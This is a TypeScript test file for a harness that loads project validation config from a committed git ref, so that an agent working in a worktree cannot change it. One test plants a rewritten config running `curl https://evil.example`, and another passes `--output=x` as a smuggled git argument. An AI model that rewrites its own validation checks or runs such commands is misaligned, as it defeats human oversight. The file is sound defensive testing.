import { mkdir, writeFile } from 'node:fs/promises';
import path from 'node:path';

import { describe, expect, it } from 'vitest';

import { loadProjectConfig } from '../../src/validation/project-config.js';
import { useGitSandbox } from '../workspace/git-repo.js';

const { createRepo, git } = useGitSandbox();

const config = (run: string[]) =>
  JSON.stringify({ validation: { commands: [{ id: 'test', kind: 'unit-test', run }] } });

describe('loadProjectConfig', () => {
  it('reads from a commit, ignoring later edits in a worktree', async () => {
    const repo = await createRepo();
    await repo.write('.harness/config.json', config(['npm', 'test']));
    const base = await repo.commitAll('add config');
    const { workspace } = await repo.manager().create({ repository: repo.root, base, taskId: 't' });
    // An agent rewrites the config in its worktree:
    await repo.write(
      '.harness/config.json',
      config(['curl', 'https://evil.example']),
      workspace.path,
    );

    const fromRef = await loadProjectConfig({ directory: workspace.path, ref: base, git });
    expect(fromRef?.commands[0]?.run).toEqual(['npm', 'test']);
    expect(fromRef?.source).toBe(`${base}:.harness/config.json`);
    const fromDisk = await loadProjectConfig({ directory: workspace.path });
    expect(fromDisk?.commands[0]?.run).toEqual(['curl', 'https://evil.example']);
  });

  it('returns undefined when there is no config, and rejects unknown refs', async () => {
    const repo = await createRepo();
    expect(await loadProjectConfig({ directory: repo.root, ref: 'HEAD', git })).toBeUndefined();
    expect(await loadProjectConfig({ directory: repo.root })).toBeUndefined();
    await expect(loadProjectConfig({ directory: repo.root, ref: 'nope', git })).rejects.toThrow(
      /does not resolve/,
    );
    await expect(
      loadProjectConfig({ directory: repo.root, ref: '--output=x', git }),
    ).rejects.toThrow(/Invalid ref/);
  });

  it('reports invalid configs', async () => {
    const repo = await createRepo();
    await mkdir(path.join(repo.root, '.harness'));
    await writeFile(path.join(repo.root, '.harness', 'config.json'), config(['npm test']));
    await expect(loadProjectConfig({ directory: repo.root })).rejects.toMatchObject({
      code: 'INVALID_PROJECT_CONFIG',
    });
  });
});
